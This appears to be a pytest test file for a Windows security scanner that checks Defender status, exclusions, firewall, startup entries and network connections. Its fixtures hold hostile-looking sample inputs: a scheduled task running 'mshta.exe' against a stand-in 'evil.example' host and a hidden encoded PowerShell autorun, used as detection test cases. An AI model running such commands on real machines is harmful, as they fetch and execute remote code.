"""Тесты модуля «Безопасность» (security_scanner.py)."""

from __future__ import annotations

import hashlib
import json

import security_scanner as sec
import startup as su


def test_parse_defender_status_active_and_outdated():
    active = sec.parse_defender_status(
        {
            "available": True,
            "av_enabled": True,
            "rt_enabled": True,
            "antispyware": True,
            "sig_version": "1.421.123.0",
            "sig_updated": "24.12.2026 09:00",
            "sig_age": 1,
            "quick_scan_age": 2,
            "products": [{"name": "Windows Defender", "state": 397568}],
        }
    )
    assert active.available is True
    assert active.summary_tone == "ok"
    assert active.summary_label == "Защита активна"
    assert active.third_party_av == []

    old = sec.parse_defender_status(
        {"available": True, "av_enabled": True, "rt_enabled": True, "sig_age": 15}
    )
    assert old.summary_tone == "warn"
    assert "устарели" in old.summary_label.lower()


def test_parse_defender_status_third_party_fallback():
    st = sec.parse_defender_status(
        {
            "available": True,
            "av_enabled": False,
            "rt_enabled": False,
            "products": [
                {"name": "Windows Defender", "state": 393472},
                {"name": "Kaspersky Free", "state": 266240},
            ],
        }
    )
    assert st.third_party_av == ["Kaspersky Free"]
    assert st.summary_tone == "accent"
    assert "Kaspersky Free" in st.summary_label


def test_defender_exclusions_flags_suspicious_and_review():
    findings = sec.parse_defender_exclusions(
        {
            "available": True,
            "paths": [r"C:\Users\danil\AppData\Local\Temp", r"D:\Projects\MyTool"],
            "processes": ["powershell.exe", "node.exe"],
            "extensions": [".exe", ".log"],
        }
    )
    by_target = {f.target: f for f in findings}
    assert by_target[r"C:\Users\danil\AppData\Local\Temp"].severity == "suspicious"
    assert by_target[r"D:\Projects\MyTool"].severity == "review"
    assert by_target["powershell.exe"].severity == "suspicious"
    assert by_target["node.exe"].severity == "review"
    assert by_target[".exe"].severity == "suspicious"
    assert by_target[".log"].severity == "review"


def test_hardening_status_all_four_checks():
    ok_items = sec.parse_hardening_status(
        {
            "firewall": [
                {"name": "Domain", "enabled": True},
                {"name": "Private", "enabled": True},
                {"name": "Public", "enabled": True},
            ],
            "uac_lua": 1,
            "uac_prompt": 5,
            "smartscreen_explorer": "Warn",
            "smartscreen_policy": None,
            "rdp_deny": 1,
        }
    )
    by_key = {i.key: i for i in ok_items}
    assert by_key["firewall"].status == "ok"
    assert by_key["uac"].status == "ok"
    assert by_key["smartscreen"].status == "ok"
    assert by_key["rdp"].status == "ok" and by_key["rdp"].value == "Закрыт"

    weak_items = sec.parse_hardening_status(
        {
            "firewall": [{"name": "Public", "enabled": False}],
            "uac_lua": 0,
            "smartscreen_explorer": "Off",
            "rdp_deny": 0,
        }
    )
    w = {i.key: i for i in weak_items}
    assert w["firewall"].status == "danger"
    assert w["uac"].status == "danger"
    assert w["smartscreen"].status == "warn"
    assert w["rdp"].status == "warn" and w["rdp"].value == "Открыт"


def test_network_connections_filters_private_and_flags_unsigned():
    rows = [
        # локальный трафик — должен отфильтроваться
        {"pid": 1, "process": "local.exe", "path": r"C:\a.exe", "remote_ip": "192.168.1.5", "remote_port": 443, "sig_status": "NotSigned"},
        # подписанный браузер
        {
            "pid": 100,
            "process": "msedge.exe",
            "path": r"C:\Program Files (x86)\Microsoft\Edge\msedge.exe",
            "remote_ip": "13.107.21.200",
            "remote_port": 443,
            "sig_status": "Valid",
            "signer": 'CN="Microsoft Corporation", O=Microsoft',
        },
        # неподписанный из Temp -> suspicious
        {
            "pid": 666,
            "process": "miner.exe",
            "path": r"C:\Users\danil\AppData\Local\Temp\miner.exe",
            "remote_ip": "185.100.10.20",
            "remote_port": 3333,
            "sig_status": "NotSigned",
            "signer": "",
        },
        # неподписанный из Program Files -> review
        {
            "pid": 200,
            "process": "custom.exe",
            "path": r"C:\Tools\custom.exe",
            "remote_ip": "1.1.1.1",
            "remote_port": 443,
            "sig_status": "NotSigned",
            "signer": "",
        },
    ]
    conns = sec.parse_network_connections(rows)
    assert len(conns) == 3
    assert conns[0].process == "miner.exe" and conns[0].severity == "suspicious"
    assert conns[1].process == "custom.exe" and conns[1].severity == "review"
    assert conns[2].process == "msedge.exe" and conns[2].severity == "safe"
    assert conns[2].signer == "Microsoft Corporation"


def test_hosts_file_audit(tmp_path):
    hosts = tmp_path / "hosts"
    hosts.write_text(
        "# comment\n127.0.0.1 localhost\n::1 localhost\n127.0.0.1 kaspersky.ru\n10.0.0.5 my.local\n",
        encoding="utf-8",
    )
    findings = sec.audit_hosts_file(str(hosts))
    assert len(findings) == 2
    assert findings[0].severity == "suspicious" and "kaspersky.ru" in findings[0].target
    assert findings[1].severity == "review" and "my.local" in findings[1].target


def test_heuristics_startup_tasks_and_processes(tmp_path):
    reg = su.FakeRegistry(
        {
            (su.HKCU, su.RUN): {
                "NormalApp": r'"C:\Program Files\App\app.exe"',
                "BadTemp": r'"C:\Users\danil\AppData\Local\Temp\dropper.exe"',
                "BadEnc": r"powershell.exe -WindowStyle Hidden -enc SQBFAFgA",
            }
        }
    )

    def fake_runner(script: str, timeout: int = 25):
        payload = {
            "tasks": [
                {"name": "Updater", "path": "\\", "command": "mshta.exe http://evil.example/a.hta"},
                {"name": "GoodTask", "path": "\\", "command": r"C:\Program Files\Tool\tool.exe"},
            ],
            "processes": [
                {"name": "ok.exe", "pid": 10, "path": r"C:\Windows\System32\ok.exe", "cmd": "ok.exe"},
                {"name": "dl.exe", "pid": 20, "path": r"C:\Users\danil\Downloads\dl.exe", "cmd": "dl.exe"},
            ],
        }
        return 0, json.dumps(payload)

    hosts = tmp_path / "hosts"
    hosts.write_text("127.0.0.1 localhost\n", encoding="utf-8")

    findings = sec.audit_heuristics(registry=reg, runner=fake_runner, hosts_path=str(hosts))
    cats = {(f.category, f.severity) for f in findings}
    assert ("Автозагрузка", "suspicious") in cats
    assert ("Планировщик", "suspicious") in cats
    assert ("Процессы", "suspicious") in cats
    assert len(findings) == 4


def test_inspect_file_sha256_signature_and_virustotal(tmp_path):
    f = tmp_path / "sample.exe"
    content = b"MZ-test-binary-payload"
    f.write_bytes(content)
    expected_sha = hashlib.sha256(content).hexdigest()

    def fake_valid(_s, _t):
        return 0, json.dumps({"status": "Valid", "signer": 'CN="Valve Corp.", O=Valve'})

    res_ok = sec.inspect_file(str(f), runner=fake_valid)
    assert res_ok.exists is True
    assert res_ok.sha256 == expected_sha
    assert res_ok.signer == "Valve Corp."
    assert res_ok.severity == "safe"
    assert res_ok.virustotal_url == f"https://www.virustotal.com/gui/file/{expected_sha}"

    def fake_unsigned(_s, _t):
        return 0, json.dumps({"status": "NotSigned", "signer": ""})

    res_warn = sec.inspect_file(str(f), runner=fake_unsigned)
    assert res_warn.severity in ("review", "suspicious")

    missing = sec.inspect_file(str(tmp_path / "nope.exe"), runner=fake_valid)
    assert missing.exists is False


def test_defender_actions_with_fake_runner():
    ok, msg = sec.run_quick_scan(runner=lambda s, t: (0, "OK"))
    assert ok is True and "завершена" in msg.lower()

    ok2, msg2 = sec.run_custom_scan(r"C:\Downloads", runner=lambda s, t: (0, "OK"))
    assert ok2 is True and "Downloads" in msg2

    ok3, msg3 = sec.update_signatures(runner=lambda s, t: (1, "Service stopped"))
    assert ok3 is False and "Service stopped" in msg3


def test_defender_exclusions_non_admin_na():
    findings = sec.parse_defender_exclusions(
        {
            "available": True,
            "paths": ["N/A: Must be an administrator to view exclusions"],
            "processes": ["N/A: Must be an administrator to view exclusions"],
            "extensions": ["N/A: Must be an administrator to view exclusions"],
        }
    )
    assert len(findings) == 1
    assert findings[0].severity == "review"
    assert "администратора" in findings[0].title.lower()
